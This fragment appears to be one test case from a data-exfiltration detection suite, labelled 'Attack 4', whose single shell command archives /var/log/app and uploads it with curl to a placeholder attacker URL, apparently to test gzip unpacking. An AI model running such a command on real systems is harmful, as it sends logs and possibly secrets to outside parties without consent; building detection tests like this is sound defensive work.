# Attack 4: logs as an archive to the attacker URL (tests gzip unpacking)
tar czf /tmp/logs.tgz /var/log/app && curl -s -H "$AUTH" -F "file=@/tmp/logs.tgz" "$URL"
